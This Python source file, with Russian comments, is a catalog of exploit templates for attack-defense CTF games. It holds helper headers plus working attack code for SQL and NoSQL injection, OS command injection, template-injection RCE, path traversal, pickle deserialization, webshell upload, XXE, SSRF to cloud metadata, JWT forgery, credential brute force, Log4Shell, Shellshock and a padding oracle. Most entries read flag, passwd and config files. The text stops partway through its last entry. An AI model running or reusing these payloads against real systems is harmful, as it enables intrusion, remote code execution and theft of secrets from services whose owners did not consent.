"""Каталог эксплойтов A/D: большая встроенная база заготовок под типовые уязвимости.

Каждая запись — самостоятельный шаблон на стандартной библиотеке Python 3: принимает IP
цели первым аргументом, читает подсказки из ATTACK_DATA и печатает найденные флаги по строке.
Это именно заготовки под санкционированную игру: перед включением в ферму их правят под
конкретный сервис соперника (порт, пути, имена параметров) и проверяют на тестовой цели.

Поиск по каталогу: по имени, описанию, тегам, классу уязвимости и CVE. Импорт в свои
эксплойты создаёт выключенную копию с метаданными (CVE, класс, теги, источник = catalog).
"""
import re

# Общая «шапка» для HTTP-эксплойтов: сессия с cookie, помощник http() и вывод флагов emit().
HTTP = r'''#!/usr/bin/env python3
# Эксплойт A/D. Цель — первый аргумент. Правьте PORT и пути под сервис соперника.
# Печатает найденные флаги по одному в строке; ферма сдаёт их на табло.
import sys, os, re, json, time, base64, hashlib, itertools, string
import urllib.request, urllib.parse, urllib.error, http.cookiejar
TARGET = sys.argv[1]
PORT = 80                                              # TODO: порт сервиса у соперника
DATA = json.loads(os.environ.get('ATTACK_DATA') or '{}')   # flag id / подсказки от фермы
FLAG = re.compile(r'[A-Z0-9]{31}=')                    # TODO: формат флага вашей игры
_jar = http.cookiejar.CookieJar()
_opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(_jar))
def http(path, data=None, headers=None, method=None, timeout=8):
    """Запрос к сервису цели. data: dict → форма, str/bytes → тело как есть."""
    url = 'http://%s:%d%s' % (TARGET, PORT, path)
    if isinstance(data, dict):
        data = urllib.parse.urlencode(data).encode()
    elif isinstance(data, str):
        data = data.encode()
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    try:
        with _opener.open(req, timeout=timeout) as resp:
            return resp.read(1 << 20).decode('utf-8', 'replace')
    except urllib.error.HTTPError as exc:
        return exc.read(1 << 20).decode('utf-8', 'replace')
    except (urllib.error.URLError, OSError) as exc:
        print('err:', exc, file=sys.stderr)
        return ''
def emit(*texts):
    """Напечатать все флаги из переданных строк. Возвращает True, если что-то нашли."""
    found = set()
    for text in texts:
        found.update(FLAG.findall(text if isinstance(text, str) else str(text)))
    for flag in sorted(found):
        print(flag)
    return bool(found)

'''

# Шапка для сырых TCP-сервисов.
TCP = r'''#!/usr/bin/env python3
# Эксплойт A/D для сырого TCP-сервиса. Цель — первый аргумент.
import sys, os, re, json, socket, time
TARGET = sys.argv[1]
PORT = 9000                                            # TODO: порт сервиса у соперника
DATA = json.loads(os.environ.get('ATTACK_DATA') or '{}')
FLAG = re.compile(rb'[A-Z0-9]{31}=')
def talk(lines, recv_timeout=6.0):
    """Отправить строки и собрать весь ответ (bytes)."""
    out = b''
    with socket.create_connection((TARGET, PORT), timeout=8) as sock:
        sock.settimeout(recv_timeout)
        try:
            out += sock.recv(4096)
        except socket.timeout:
            pass
        for line in lines:
            sock.sendall(line if isinstance(line, bytes) else (line.encode() + b'\n'))
            time.sleep(0.05)
            try:
                while True:
                    chunk = sock.recv(4096)
                    if not chunk:
                        break
                    out += chunk
            except socket.timeout:
                pass
    return out
def emit(blob):
    found = sorted(set(FLAG.findall(blob if isinstance(blob, bytes) else blob.encode())))
    for flag in found:
        print(flag.decode())
    return bool(found)

'''

# Шапка для pwn-заготовок: удалённое взаимодействие без сторонних библиотек.
PWN = r'''#!/usr/bin/env python3
# Заготовка pwn для A/D. Цель — первый аргумент. Правьте смещения и адреса под бинарь.
import sys, os, re, json, socket, struct, time
TARGET, PORT = sys.argv[1], 9000                       # TODO: порт сервиса
DATA = json.loads(os.environ.get('ATTACK_DATA') or '{}')
FLAG = re.compile(rb'[A-Z0-9]{31}=')
p64 = lambda x: struct.pack('<Q', x)
p32 = lambda x: struct.pack('<I', x)
class Remote:
    def __init__(self):
        self.s = socket.create_connection((TARGET, PORT), timeout=8)
        self.s.settimeout(6.0)
        self.buf = b''
    def recv_until(self, token, limit=1 << 20):
        token = token if isinstance(token, bytes) else token.encode()
        while token not in self.buf and len(self.buf) < limit:
            try:
                chunk = self.s.recv(4096)
            except socket.timeout:
                break
            if not chunk:
                break
            self.buf += chunk
        idx = self.buf.find(token)
        if idx < 0:
            data, self.buf = self.buf, b''
            return data
        cut = idx + len(token)
        data, self.buf = self.buf[:cut], self.buf[cut:]
        return data
    def send(self, data):
        self.s.sendall(data if isinstance(data, bytes) else data.encode())
    def sendline(self, data):
        self.send((data if isinstance(data, bytes) else data.encode()) + b'\n')
    def interact_flag(self, extra=b''):
        self.send(extra)
        time.sleep(0.2)
        blob = self.buf
        try:
            while True:
                chunk = self.s.recv(4096)
                if not chunk:
                    break
                blob += chunk
        except socket.timeout:
            pass
        for flag in sorted(set(FLAG.findall(blob))):
            print(flag.decode())

'''


def _entry(slug, name, service, vuln_class, cve, tags, description, body, head=HTTP):
    return {'slug': slug, 'name': name, 'service': service, 'vuln_class': vuln_class,
            'cve': cve, 'tags': tags, 'description': description, 'code': head + body}


LIBRARY = [
    # ------------------------------------------------------------------ web · инъекции
    _entry('web-sqli-error', 'SQLi: error-based поиск и UNION-дамп', 'web', 'sqli', '',
           ['sqli', 'union', 'error', 'db', 'web'],
           'Кавычка ломает запрос и в ответе всплывает текст ошибки СУБД. Дальше — UNION-дамп '
           'таблицы с флагами. Поправьте endpoint, имя параметра и число столбцов.',
           r'''PARAM, ENDPOINT = 'id', '/item'          # TODO: уязвимый параметр и путь
ERRORS = ('sql syntax', 'sqlite', 'psycopg2', 'ora-', 'mysql_fetch', 'pdoexception', 'unrecognized token', 'near "')
probe = http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote("1' AND '1'='2")))
if any(e in probe.lower() for e in ERRORS):
    print('hint: отклик на кавычку похож на SQLi', file=sys.stderr)
for cols in range(1, 9):                               # подбор числа столбцов UNION
    cells = ','.join(['flag'] + ['NULL'] * (cols - 1)) # TODO: имя столбца/таблицы с флагом
    payload = "-1' UNION SELECT %s FROM flags-- -" % cells
    if emit(http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(payload)))):
        break
'''),
    _entry('web-sqli-boolean-blind', 'SQLi: boolean-blind посимвольный дамп', 'web', 'sqli', '',
           ['sqli', 'blind', 'boolean', 'web'],
           'Слепая инъекция: сервис по-разному отвечает на истину и ложь. Посимвольно вытягиваем '
           'секрет сравнением substr(...)>X. Задайте маркер «истины» в отклике.',
           r'''ENDPOINT, PARAM, TRUE_MARK = '/item', 'id', 'exists'   # TODO: путь, параметр, признак истины
def truth(cond):
    body = http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote("1 AND (%s)" % cond)))
    return TRUE_MARK in body
QUERY = "SELECT flag FROM flags LIMIT 1"               # TODO: что вытягиваем
out = ''
for pos in range(1, 48):
    lo, hi = 32, 126
    if not truth("ascii(substr((%s),%d,1))>0" % (QUERY, pos)):
        break
    while lo < hi:
        mid = (lo + hi) // 2
        if truth("ascii(substr((%s),%d,1))>%d" % (QUERY, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    out += chr(lo)
emit(out)
'''),
    _entry('web-sqli-time-blind', 'SQLi: time-based слепая инъекция', 'web', 'sqli', '',
           ['sqli', 'blind', 'time', 'web'],
           'Нет видимой разницы в ответе — используем задержку (SLEEP/pg_sleep). Истина, если ответ '
           'дольше порога. Медленно, но работает против «немых» сервисов.',
           r'''ENDPOINT, PARAM = '/item', 'id'
def truth(cond, delay=2):
    payload = "1 AND IF((%s),SLEEP(%d),0)" % (cond, delay)   # TODO: синтаксис под СУБД
    t = time.time()
    http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(payload)), timeout=delay + 5)
    return time.time() - t > delay
QUERY = "SELECT flag FROM flags LIMIT 1"
out = ''
for pos in range(1, 48):
    if not truth("ascii(substr((%s),%d,1))>0" % (QUERY, pos)):
        break
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi) // 2
        if truth("ascii(substr((%s),%d,1))>%d" % (QUERY, pos, mid)):
            lo = mid + 1
        else:
            hi = mid
    out += chr(lo)
emit(out)
'''),
    _entry('web-nosqli-auth', 'NoSQLi: обход входа и дамп (Mongo/JSON)', 'web', 'nosqli', '',
           ['nosqli', 'mongo', 'auth', 'bypass', 'web'],
           'JSON-операторы $ne/$gt/$regex подменяют проверку пароля или вытягивают данные по символу. '
           'Шлём application/json логин и перебираем секрет через $regex.',
           r'''LOGIN = '/api/login'                       # TODO: путь входа/запроса
hdr = {'Content-Type': 'application/json'}
body = http(LOGIN, json.dumps({'user': 'admin', 'pass': {'$ne': None}}), hdr, 'POST')
emit(body)
# Посимвольный дамп секрета через $regex (если есть «залогинен»-признак)
alpha = string.ascii_letters + string.digits + '{}_-='
secret = ''
for _ in range(48):
    for ch in alpha:
        probe = http(LOGIN, json.dumps({'user': 'admin',
                     'pass': {'$regex': '^' + re.escape(secret + ch)}}), hdr, 'POST')
        if 'welcome' in probe.lower() or 'token' in probe.lower():   # TODO: признак истины
            secret += ch
            break
    else:
        break
emit(secret)
'''),
    _entry('web-cmdi', 'Инъекция команд ОС', 'web', 'cmdi', '',
           ['cmdi', 'rce', 'web', 'shell'],
           'Пользовательский ввод попадает в вызов shell. Через ; | $() выполняем команду и читаем '
           'флаги из файлов. Поправьте endpoint и имя параметра.',
           r'''ENDPOINT, PARAM = '/ping', 'host'          # TODO: путь и параметр
for sep in (';', '|', '&&', '$(', '`'):
    cmd = "%s cat /flag* /home/*/flag* 2>/dev/null" % sep
    payload = {PARAM: '127.0.0.1 ' + cmd + (')' if sep == '$(' else '')}
    if emit(http(ENDPOINT, payload, method='POST')) or emit(http('%s?%s' % (ENDPOINT, urllib.parse.urlencode(payload)))):
        break
'''),
    _entry('web-ssti-jinja2', 'SSTI: Jinja2/Python RCE', 'web', 'ssti', '',
           ['ssti', 'jinja2', 'flask', 'rce', 'python', 'web'],
           'Шаблонизатор исполняет {{ ... }}. Канарейка {{7*7}} даёт 49 — значит, можно дойти до '
           'RCE через цепочку классов и читать флаги.',
           r'''ENDPOINT, PARAM = '/profile', 'name'       # TODO: отражающий ввод
if '49' in http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote('{{7*7}}'))):
    print('hint: {{7*7}}=49 — Jinja2 SSTI', file=sys.stderr)
rce = ("{{cycler.__init__.__globals__.os.popen('cat /flag* /home/*/flag* 2>/dev/null').read()}}")
emit(http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(rce))))
'''),
    _entry('web-ssti-freemarker', 'SSTI: Freemarker (Java) RCE', 'web', 'ssti', '',
           ['ssti', 'freemarker', 'java', 'rce', 'web'],
           'Java-шаблонизатор Freemarker исполняет ${...}. Через freemarker.template.utility.Execute '
           'запускаем команду и читаем флаг.',
           r'''ENDPOINT, PARAM = '/render', 'tpl'          # TODO: уязвимый ввод
if '49' in http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote('${7*7}'))):
    print('hint: ${7*7}=49 — SSTI', file=sys.stderr)
rce = '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("cat /flag.txt")}'
emit(http(ENDPOINT, {PARAM: rce}, method='POST'),
     http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(rce))))
'''),
    _entry('web-ssti-twig', 'SSTI: Twig/Smarty (PHP) RCE', 'web', 'ssti', '',
           ['ssti', 'twig', 'smarty', 'php', 'rce', 'web'],
           'PHP-шаблонизатор исполняет {{ }} / {php}. Через filter(system) или прямой {php} выполняем '
           'команду. Проверьте канарейкой {{7*7}}.',
           r'''ENDPOINT, PARAM = '/render', 'name'
if '49' in http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote('{{7*7}}'))):
    print('hint: SSTI', file=sys.stderr)
for rce in ("{{['cat /flag.txt']|filter('system')}}",
            "{{['id']|map('system')|join}}",
            "{php}echo file_get_contents('/flag.txt');{/php}"):
    if emit(http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(rce)))):
        break
'''),
    # ------------------------------------------------------------------ web · файлы и десериализация
    _entry('web-lfi-traversal', 'Обход путей / LFI: чтение файлов', 'web', 'lfi', '',
           ['lfi', 'traversal', 'path', 'web'],
           'Параметр с именем файла не фильтруется — через ../ читаем произвольные файлы, в том числе '
           'флаги сервиса и исходники.',
           r'''ENDPOINT, PARAM = '/download', 'file'       # TODO: параметр с путём
TARGETS = ['/flag.txt', '/flag', '/app/flag.txt', '/home/ctf/flag', 'flag.txt',
           '../../../../../../etc/passwd']
for depth in range(0, 8):
    for t in TARGETS:
        payload = ('../' * depth) + t.lstrip('/')
        if emit(http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(payload)))):
            sys.exit(0)
'''),
    _entry('web-lfi-php-filter', 'LFI → исходники через php://filter', 'web', 'lfi', '',
           ['lfi', 'php', 'filter', 'source', 'web'],
           'PHP-обёртка php://filter отдаёт исходник в base64 — читаем ключи, секреты и логику, затем '
           'извлекаем флаги. Полезно для разбора чужого сервиса.',
           r'''ENDPOINT, PARAM = '/index.php', 'page'       # TODO
for page in ('config', 'index', 'db', 'flag'):
    w = 'php://filter/convert.base64-encode/resource=%s.php' % page
    body = http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(w)))
    for chunk in re.findall(r'[A-Za-z0-9+/]{40,}={0,2}', body):
        try:
            emit(base64.b64decode(chunk).decode('utf-8', 'replace'))
        except Exception:
            pass
'''),
    _entry('web-deser-pickle', 'Десериализация Python pickle → RCE', 'web', 'deser', '',
           ['deser', 'pickle', 'python', 'rce', 'web'],
           'Сервис загружает pickle из cookie/тела. Готовим объект с __reduce__, который выполняет '
           'команду и печатает флаг. Опасно и мощно — проверьте на тесте.',
           r'''import pickle
ENDPOINT, PARAM = '/load', 'data'                      # TODO: куда уходит pickle (cookie/поле)
class RCE:
    def __reduce__(self):
        return (os.system, ("cat /flag* > /tmp/.f 2>/dev/null; cat /tmp/.f",))
payload = base64.b64encode(pickle.dumps(RCE())).decode()
emit(http(ENDPOINT, {PARAM: payload}, method='POST'),
     http('/', headers={'Cookie': '%s=%s' % (PARAM, urllib.parse.quote(payload))}))
'''),
    _entry('web-deser-php', 'PHP object injection (unserialize)', 'web', 'deser', '',
           ['deser', 'php', 'unserialize', 'web'],
           'unserialize() над пользовательскими данными + магические методы (__wakeup/__destruct) = '
           'подконтрольная цепочка. Шаблон задаёт объект-гаджет под чужой класс.',
           r'''ENDPOINT, PARAM = '/profile', 'prefs'        # TODO
# Подставьте реальный класс-гаджет сервиса и его свойства.
GADGET = 'O:4:"User":1:{s:4:"role";s:5:"admin";}'      # TODO: гаджет цели
emit(http(ENDPOINT, {PARAM: GADGET}, method='POST'),
     http('/', headers={'Cookie': '%s=%s' % (PARAM, urllib.parse.quote(GADGET))}))
'''),
    _entry('web-upload-webshell', 'Загрузка файла → веб-шелл', 'web', 'upload', '',
           ['upload', 'webshell', 'rce', 'php', 'web'],
           'Нет проверки типа/расширения — заливаем .php (или .phtml/.jsp) с мини-шеллом, затем '
           'вызываем его и читаем флаги. Правьте поле формы и каталог аплоада.',
           r'''UPLOAD, FIELD, WEBDIR = '/upload', 'file', '/uploads/'   # TODO
boundary = '----adk%d' % int(time.time())
name = 'a%d.php' % (int(time.time()) % 100000)
shell = "<?php system('cat /flag* /home/*/flag* 2>/dev/null'); ?>"
body = ('--%s\r\nContent-Disposition: form-data; name="%s"; filename="%s"\r\n'
        'Content-Type: application/x-php\r\n\r\n%s\r\n--%s--\r\n' % (boundary, FIELD, name, shell, boundary))
http(UPLOAD, body.encode(), {'Content-Type': 'multipart/form-data; boundary=%s' % boundary}, 'POST')
emit(http(WEBDIR + name))
'''),
    _entry('web-xxe', 'XXE: чтение файлов через XML', 'web', 'xxe', '',
           ['xxe', 'xml', 'file', 'web'],
           'Парсер XML обрабатывает внешние сущности. Объявляем SYSTEM-сущность на файл с флагом и '
           'отражаем её в ответе.',
           r'''ENDPOINT = '/api/xml'                        # TODO: endpoint, принимающий XML
payload = ('<?xml version="1.0"?>\n'
           '<!DOCTYPE x [<!ENTITY f SYSTEM "file:///flag.txt">]>\n'
           '<data><name>&f;</name></data>')              # TODO: подставьте в отражаемое поле
emit(http(ENDPOINT, payload, {'Content-Type': 'application/xml'}, 'POST'))
'''),
    _entry('web-ssrf-internal', 'SSRF → внутренние сервисы и метаданные', 'web', 'ssrf', '',
           ['ssrf', 'metadata', 'internal', 'web'],
           'Сервис сам ходит по URL из ввода — направляем его на localhost, внутренний флаг-стор или '
           '169.254.169.254. Печатаем всё, что вернулось.',
           r'''ENDPOINT, PARAM = '/fetch', 'url'            # TODO
for u in ('http://127.0.0.1:80/flag', 'http://127.0.0.1:6379/',
          'http://169.254.169.254/latest/meta-data/', 'file:///flag.txt'):
    if emit(http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote(u)))):
        break
'''),
    # ------------------------------------------------------------------ web · доступ и утечки
    _entry('web-idor-sequential', 'IDOR: перебор чужих объектов', 'web', 'idor', '',
           ['idor', 'authz', 'enum', 'web'],
           'Идентификаторы последовательны и не проверяется владелец — перебираем id и собираем чужие '
           'записи с флагами.',
           r'''ENDPOINT = '/api/note/'                      # TODO: ресурс с инкрементным id
for i in range(1, 400):
    emit(http('%s%d' % (ENDPOINT, i)))
'''),
    _entry('web-jwt-none', 'JWT: alg=none / слабый секрет', 'web', 'auth', '',
           ['jwt', 'auth', 'bypass', 'token', 'web'],
           'Сервис принимает JWT с alg=none или подписанный слабым секретом. Куём токен админа и '
           'ходим в защищённые ручки.',
           r'''PROTECTED = '/admin'                         # TODO: защищённый путь
def b64(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(',', ':')).encode()).rstrip(b'=').decode()
none_tok = '%s.%s.' % (b64({'alg': 'none', 'typ': 'JWT'}), b64({'user': 'admin', 'role': 'admin'}))
emit(http(PROTECTED, headers={'Authorization': 'Bearer ' + none_tok}))
# Перебор слабого HMAC-секрета
import hmac
header = {'alg': 'HS256', 'typ': 'JWT'}
payload = {'user': 'admin', 'role': 'admin'}
signing = ('%s.%s' % (b64(header), b64(payload))).encode()
for secret in ('secret', 'password', 'key', 'changeme', 'admin', 'jwt', TARGET):
    sig = base64.urlsafe_b64encode(hmac.new(secret.encode(), signing, hashlib.sha256).digest()).rstrip(b'=').decode()
    if emit(http(PROTECTED, headers={'Authorization': 'Bearer %s.%s' % (signing.decode(), sig)})):
        break
'''),
    _entry('web-default-creds', 'Вход по слабым/дефолтным паролям', 'web', 'auth', '',
           ['auth', 'bruteforce', 'default', 'creds', 'web'],
           'Админка со стандартными учётками. Перебираем короткий список и, войдя, читаем секретные '
           'страницы. Правьте поля формы входа.',
           r'''LOGIN, SECRET = '/login', '/admin'           # TODO: путь входа и защищённая страница
USERS = ['admin', 'root', 'user', 'test', 'ctf']
PASS = ['admin', 'password', '123456', 'admin123', 'root', 'changeme', 'letmein', '']
for u in USERS:
    for p in PASS:
        http(LOGIN, {'username': u, 'password': p}, method='POST')  # TODO: имена полей
        if emit(http(SECRET)):
            sys.exit(0)
'''),
    _entry('web-git-exposure', 'Утечка /.git → исходники и секреты', 'web', 'secret', '',
           ['git', 'exposure', 'source', 'leak', 'recon', 'web'],
           'Каталог .git доступен по HTTP — вытягиваем служебные файлы, восстанавливаем исходники и '
           'ищем в них флаги, ключи и логику сервиса.',
           r'''for p in ('/.git/HEAD', '/.git/config', '/.git/index',
          '/.git/logs/HEAD', '/.git/COMMIT_EDITMSG'):
    emit(http(p))
# packed-refs и объекты часто раскрывают структуру — смотрите вывод в stderr
print(http('/.git/packed-refs')[:500], file=sys.stderr)
'''),
    _entry('web-env-exposure', 'Утечка /.env и конфигов', 'web', 'secret', '',
           ['env', 'config', 'leak', 'secret', 'recon', 'web'],
           'Файлы окружения и конфиги лежат в корне веб-сервера — читаем ключи БД, секреты JWT и '
           'прочее, что открывает путь к флагам.',
           r'''for p in ('/.env', '/.env.local', '/config.php', '/config.json', '/settings.py',
          '/app.py', '/docker-compose.yml', '/.env.bak', '/wp-config.php'):
    body = http(p)
    if body:
        print('--- %s ---' % p, file=sys.stderr)
        print(body[:800], file=sys.stderr)
        emit(body)
'''),
    _entry('web-backup-files', 'Резервные копии и временные файлы', 'web', 'secret', '',
           ['backup', 'leak', 'source', 'recon', 'web'],
           'Редакторы и деплой оставляют .bak, ~, .swp, .old рядом с кодом — скачиваем и читаем '
           'исходники/секреты. Задайте список имён файлов сервиса.',
           r'''NAMES = ['index', 'app', 'config', 'main', 'server', 'db', 'login']   # TODO
EXT = ['.php.bak', '.php~', '.py.bak', '.js.bak', '.bak', '.old', '.save', '.swp', '.orig', '.zip', '.tar.gz']
for n in NAMES:
    for e in EXT:
        body = http('/%s%s' % (n, e))
        if body:
            print('found /%s%s' % (n, e), file=sys.stderr)
            emit(body)
'''),
    _entry('web-werkzeug-console', 'Werkzeug debug console → RCE', 'web', 'debug', 'CVE-2019-14322',
           ['werkzeug', 'flask', 'debug', 'console', 'rce', 'python', 'web'],
           'Открытая отладочная консоль Werkzeug (/console) исполняет Python. Если доступна без PIN — '
           'это прямой RCE и чтение флагов. Проверьте наличие консоли.',
           r'''body = http('/console')
if 'Werkzeug' in body or 'CONSOLE_MODE' in body or 'interactive debugger' in body.lower():
    print('hint: открыта консоль Werkzeug /console', file=sys.stderr)
    cmd = "__import__('os').popen('cat /flag* /home/*/flag* 2>/dev/null').read()"
    out = http('/console?__debugger__=yes&cmd=%s&frm=0&s=' % urllib.parse.quote(cmd))
    emit(out)
else:
    print('консоль не открыта — нужен PIN или она выключена', file=sys.stderr)
'''),
    _entry('web-debug-traceback', 'Отладочный режим: трейсбэки и переменные', 'web', 'debug', '',
           ['debug', 'traceback', 'leak', 'web'],
           'Включённый debug отдаёт трейсбэки с кодом, путями и переменными окружения. Провоцируем '
           'ошибку и читаем раскрытые секреты.',
           r'''for p in ('/%00', '/?x[]=1', '/nonexistent-%d' % int(time.time()), '/admin/../%2e%2e'):
    body = http(p)
    if 'Traceback' in body or 'Exception' in body or 'DEBUG = True' in body:
        print(body[:1200], file=sys.stderr)
        emit(body)
'''),
    _entry('web-graphql-introspection', 'GraphQL: интроспекция и дамп', 'web', 'auth', '',
           ['graphql', 'introspection', 'api', 'web'],
           'Открытая интроспекция GraphQL раскрывает схему. Дальше дёргаем поля с секретами/флагами. '
           'Шаблон тянет схему и пробует типовые запросы.',
           r'''GQL = '/graphql'                             # TODO
hdr = {'Content-Type': 'application/json'}
schema = http(GQL, json.dumps({'query': '{__schema{types{name fields{name}}}}'}), hdr, 'POST')
print(schema[:1500], file=sys.stderr)
for q in ('{flags{value}}', '{users{id name token flag}}', '{flag}', '{secret}'):
    emit(http(GQL, json.dumps({'query': q}), hdr, 'POST'))
'''),
    _entry('web-mass-assignment', 'Mass assignment → повышение прав', 'web', 'auth', '',
           ['mass-assignment', 'authz', 'privesc', 'web'],
           'Форма/JSON принимает лишние поля (is_admin, role) и прямо пишет их в модель. Регистрируем '
           'админа и читаем приватные данные.',
           r'''REG, SECRET = '/api/register', '/api/admin/flags'    # TODO
hdr = {'Content-Type': 'application/json'}
http(REG, json.dumps({'user': 'adk%d' % int(time.time()), 'pass': 'adk12345',
     'is_admin': True, 'role': 'admin', 'admin': 1}), hdr, 'POST')
emit(http(SECRET))
'''),
    _entry('web-race-condition', 'Гонка: TOCTOU / двойное списание', 'web', 'race', '',
           ['race', 'toctou', 'logic', 'web'],
           'Проверка и действие не атомарны — параллельные запросы проходят проверку одновременно '
           '(двойная трата, повторный вывод). Шлём пачку одновременных запросов.',
           r'''import threading
ENDPOINT = '/api/redeem'                               # TODO: уязвимая операция
BODY = {'code': DATA.get('code', 'PROMO')}             # TODO
res = []
def hit():
    res.append(http(ENDPOINT, BODY, method='POST'))
ts = [threading.Thread(target=hit) for _ in range(30)]
for t in ts:
    t.start()
for t in ts:
    t.join()
emit(*res)
'''),
    _entry('web-open-redirect', 'Небезопасный редирект → кража токена', 'web', 'redirect', '',
           ['redirect', 'oauth', 'token', 'web'],
           'Параметр возврата не проверяется — уводим OAuth/сброс-токен на свой адрес. Шаблон '
           'проверяет наличие уязвимости (в игре чаще связка с ботом).',
           r'''ENDPOINT, PARAM = '/login', 'next'           # TODO
body = http('%s?%s=%s' % (ENDPOINT, PARAM, urllib.parse.quote('//evil.example/')), method=None)
if 'evil.example' in body or 'Location' in body:
    print('hint: редирект не валидируется', file=sys.stderr)
emit(body)
'''),
    _entry('web-insecure-token', 'Предсказуемый токен сессии/сброса', 'web', 'crypto', '',
           ['token', 'prng', 'session', 'reset', 'web'],
           'Токен выдаётся из времени/счётчика/MD5(seed) — предсказываем и угоняем чужую сессию или '
           'сброс пароля. Правьте генератор под наблюдаемый формат.',
           r'''RESET = '/reset?token='                      # TODO: формат токена
now = int(time.time())
for t in range(now - 5, now + 2):
    for guess in (hashlib.md5(str(t).encode()).hexdigest(),
                  hashlib.sha1(str(t).encode()).hexdigest()):
        if emit(http(RESET + guess)):
            sys.exit(0)
'''),
    _entry('web-api-authz-bypass', 'Пропущенная авторизация на API', 'web', 'auth', '',
           ['authz', 'api', 'bypass', 'web'],
           'Ручка проверяет вход, но не права, либо внутренний путь открыт напрямую. Перебираем '
           'типовые привилегированные эндпоинты.',
           r'''for p in ('/api/admin/flags', '/api/internal/flag', '/api/v1/users',
          '/admin/export', '/api/debug', '/actuator/env', '/metrics'):
    emit(http(p, headers={'X-Forwarded-For': '127.0.0.1', 'X-Original-URL': p}))
'''),
    _entry('web-cve-2021-44228-log4shell', 'Log4Shell: JNDI в логируемом поле', 'web', 'rce',
           'CVE-2021-44228', ['log4j', 'jndi', 'rce', 'java', 'cve', 'web'],
           'Уязвимый Log4j исполняет ${jndi:...} при логировании заголовков. В игре используется со '
           'своим LDAP/RMI-листенером. Шаблон отправляет маркер в типовые поля.',
           r'''# ВАЖНО: нужен ваш JNDI-листенер в игровой сети (LDAP/RMI), сюда подставьте его адрес.
LISTENER = DATA.get('jndi', 'ldap://YOUR-LISTENER:1389/a')   # TODO
mark = '${jndi:%s}' % LISTENER
for hdr in ('User-Agent', 'X-Api-Version', 'Referer', 'X-Forwarded-For'):
    http('/', headers={hdr: mark})
print('маркер отправлен; ловите коллбэк на листенере и доставайте флаг', file=sys.stderr)
'''),
    _entry('web-cve-2014-6271-shellshock', 'Shellshock: RCE через CGI', 'web', 'rce',
           'CVE-2014-6271', ['shellshock', 'bash', 'cgi', 'rce', 'cve', 'web'],
           'Старый bash исполняет код из переменных окружения. Если сервис дергает CGI, через '
           'заголовок выполняем команду и читаем флаг.',
           r'''PAYLOAD = '() { :;}; echo; /bin/cat /flag* /home/*/flag* 2>/dev/null'
for cgi in ('/cgi-bin/status', '/cgi-bin/test.cgi', '/cgi-bin/', '/'):
    emit(http(cgi, headers={'User-Agent': PAYLOAD, 'Cookie': PAYLOAD}))
'''),
    # ------------------------------------------------------------------ crypto
    _entry('crypto-ecb-cutpaste', 'ECB: перестановка блоков (cut-and-paste)', 'crypto', 'crypto', '',
           ['ecb', 'blockcipher', 'auth', 'crypto'],
           'Режим ECB шифрует одинаковые блоки одинаково. Подбираем ввод так, чтобы собрать из блоков '
           'токен админа. Шаблон выравнивает блоки по 16 байт.',
           r'''# Работает против cookie/токена в ECB. Правьте под формат «user=...&role=...».
REG = '/register'                                      # TODO
# 1) получите блок с role=admin, 2) соберите токен из чужих блоков.
print('ECB cut-and-paste: выровняйте поля по 16 байт и переставьте блоки шифртекста', file=sys.stderr)
body = http(REG, {'user': 'A' * 16 + 'admin' + '\x0b' * 11}, method='POST')
emit(body)
''', head=TCP.replace("PORT = 9000", "PORT = 80")),
    _entry('crypto-padding-oracle', 'CBC padding oracle: расшифровка', 'crypto', 'crypto', '',
           ['cbc', 'padding-oracle', 'crypto'],
           'Сервис по-разному реагирует на верный/битый паддинг — классический oracle. Шаблон '
           'расшифровывает перехваченный токен побайтово. Задайте проверку «паддинг ок».',
           r'''# TODO: функция oracle(ct_bytes) -> True, если паддинг валиден (по ответу сервиса).
def oracle(ct):
    body = http('/check', {'token': base64.b64encode(ct).decode()}, method='POST')
    return 'padding' not in body.lower()               # TODO: признак валидного паддинга
CT = base64.b64decode(DATA.get('token', ''))           # перехваченный шифртекст
BS = 16
if len(CT) >= 2 * BS:
    blocks = [CT[i:i + BS] for i in range(0, len(CT), BS)]
    recovered = b''
    for b in range(1, len(blocks)):
        prev, cur, inter = blocks[b - 1], blocks[b], bytearray(BS)
        for pad in range(1, BS + 1):
            forged = bytearray(BS)
            for k in range(1, pad):
                forged[BS - k] = inter[BS - k] ^ pad
            for guess in range(256):
                forged[BS - pad] = guess
                if oracle(bytes(forged) + cur):
                    inter[BS - pad] = guess ^ pad
                    break
        recovered += bytes(inter[i] ^ prev[i] for i in range(BS))
    emit(recovered.decode('utf-8', 'replace'))
'''),
    _entry('crypto-weak-prng', 'Предсказуемый PRNG: подделка токена', 'crypto', 'crypto', '',
           ['prng', 'random', 'mt19937', 'crypto'],
           'Токены из random/mt19937 с известным сидом предсказуемы. Шаблон воспроизводит генератор '
           'от времени старта и куёт валидный токен.',
           r'''import random
AUTH = '/admin'                                        # TODO
now = int(time.time())
for seed in range(now - 10, now + 1):                  # TODO: источник сида
    r = random.Random(seed)
    token = ''.join(r.choice(string.ascii_letters + string.digits) for _ in range(32))  # TODO: формат
    if emit(http(AUTH, headers={'Cookie': 'session=' + token})):
        break
'''),
    _entry('crypto-hash-length-extension', 'Length extension: подделка MAC', 'crypto', 'crypto', '',
           ['hash', 'length-extension', 'mac', 'md5', 'sha1', 'crypto'],
           'MAC как H(secret||data) уязвим к расширению длины. Дописываем &admin=1 и пересчитываем '
           'подпись без знания секрета. Шаблон задаёт известные данные и подпись.',
           r'''# Классика: нужен hashpumpy или ручная реализация MD/SHA. Здесь — каркас запроса.
